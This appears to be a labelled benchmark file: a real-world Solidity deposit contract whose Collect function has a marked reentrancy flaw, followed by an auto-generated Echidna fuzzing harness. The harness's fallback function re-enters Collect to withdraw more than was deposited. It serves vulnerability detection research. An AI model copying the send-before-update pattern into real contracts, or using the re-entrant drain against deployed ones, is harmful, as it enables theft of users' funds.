
/*
 * @source: etherscan.io 
 * @author: -
 * @vulnerable_at_lines: 55
 */

pragma solidity ^0.4.19;

contract ACCURAL_DEPOSIT
{
    mapping (address=>uint256) public balances;   
   
    uint public MinSum = 1 ether;
    
    LogFile Log = LogFile(0x0486cF65A2F2F3A392CBEa398AFB7F5f0B72FF46);
    
    bool intitalized;
    
    function SetMinSum(uint _val)
    public
    {
        if(intitalized)revert();
        MinSum = _val;
    }
    
    function SetLogFile(address _log)
    public
    {
        if(intitalized)revert();
        Log = LogFile(_log);
    }
    
    function Initialized()
    public
    {
        intitalized = true;
    }
    
    function Deposit()
    public
    payable
    {
        balances[msg.sender]+= msg.value;
        Log.AddMessage(msg.sender,msg.value,"Put");
    }
    
    function Collect(uint _am)
    public
    payable
    {
        if(balances[msg.sender]>=MinSum && balances[msg.sender]>=_am)
        {
            // <yes> <report> REENTRANCY
            if(msg.sender.call.value(_am)())
            {
                balances[msg.sender]-=_am;
                Log.AddMessage(msg.sender,_am,"Collect");
            }
        }
    }
    
    function() 
    public 
    payable
    {
        Deposit();
    }
    
}



contract LogFile
{
    struct Message
    {
        address Sender;
        string  Data;
        uint Val;
        uint  Time;
    }
    
    Message[] public History;
    
    Message LastMsg;
    
    function AddMessage(address _adr,uint _val,string _data)
    public
    {
        LastMsg.Sender = _adr;
        LastMsg.Time = now;
        LastMsg.Val = _val;
        LastMsg.Data = _data;
        History.push(LastMsg);
    }
}

// ===== AUTO-GENERATED ECHIDNA HARNESS (LLM) =====
pragma solidity ^0.4.19;

contract EchidnaHarness {
    ACCURAL_DEPOSIT public target;
    uint256 public deposited;
    uint256 public withdrawn;

    function EchidnaHarness() public payable {
        target = new ACCURAL_DEPOSIT();
        target.Initialized();  // Initialize the contract to allow further actions
        target.Deposit.value(2 ether)();  // attacker deposits 2 ETH to ensure sufficient balance
        deposited = 2 ether;
    }

    function attack() public {
        target.Collect(1 ether);
        assert(withdrawn <= deposited);  // assertion fails => reentrancy CONFIRMED
    }

    function() public payable {
        withdrawn += msg.value;
        if (address(target).balance >= 1 ether) {
            target.Collect(1 ether);  // re-enter before balance is decremented
        }
    }
}
